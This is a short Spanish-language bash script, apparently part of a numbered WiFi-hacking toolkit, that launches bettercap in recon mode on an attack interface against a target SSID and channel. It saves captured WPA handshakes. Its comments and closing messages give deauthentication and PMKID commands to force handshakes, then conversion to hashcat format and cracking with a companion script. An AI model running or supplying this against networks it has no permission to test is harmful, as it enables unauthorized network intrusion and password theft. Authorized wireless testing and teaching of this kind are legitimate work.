#!/usr/bin/env bash
# =============================================================================
#  07-bettercap.sh — Recon + captura con bettercap (framework estándar)
# =============================================================================
#  bettercap es LA navaja suiza del pentest WiFi/red. Esto lo lanza en modo
#  recon sobre tu antena, mapeando APs y clientes y guardando los handshakes
#  que capture. Saber bettercap suma mucho en entrevistas.
#
#  Dentro de bettercap (consola interactiva), comandos útiles:
#     wifi.show                         -> ver APs y clientes
#     wifi.recon.channel 1,6,11         -> fijar canales
#     wifi.deauth <BSSID>               -> forzar handshake de ese AP
#     wifi.assoc <BSSID>                -> pedir PMKID (clientless)
#     quit                              -> salir
#  Los handshakes quedan en ~/capturas/bettercap-handshakes.pcapng
#  Conviértelos:  hcxpcapngtool -o hs.hc22000 ~/capturas/bettercap-handshakes.pcapng
#
#  Uso:   sudo bash 07-bettercap.sh
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"
command -v bettercap >/dev/null || { err "bettercap no está instalado (sudo apt install bettercap)."; exit 1; }

CAP="$DIR/.bettercap-recon.cap"
HSFILE="$CAP_DIR/bettercap-handshakes.pcapng"
cat > "$CAP" <<C
set wifi.handshakes.file $HSFILE
set wifi.handshakes.aggregate false
set \$ "wi-hack-fi» "
events.clear
wifi.recon on
wifi.recon.channel $CANAL
wifi.show
C

info "Lanzando bettercap sobre $IF_ATACA (objetivo $SSID canal $CANAL)…"
info "Handshakes se guardarán en: $HSFILE"
info "Para forzar el handshake del objetivo, dentro escribe:  wifi.deauth $BSSID"
info "Sal con:  quit"
sleep 2
bettercap -iface "$IF_ATACA" -caplet "$CAP"

echo
ok "bettercap cerrado. Si capturaste algo:"
ok "   hcxpcapngtool -o $CAP_DIR/bettercap.hc22000 $HSFILE"
ok "   luego crackéalo:  bash $DIR/crackear-en-pc.sh $CAP_DIR/bettercap.hc22000"
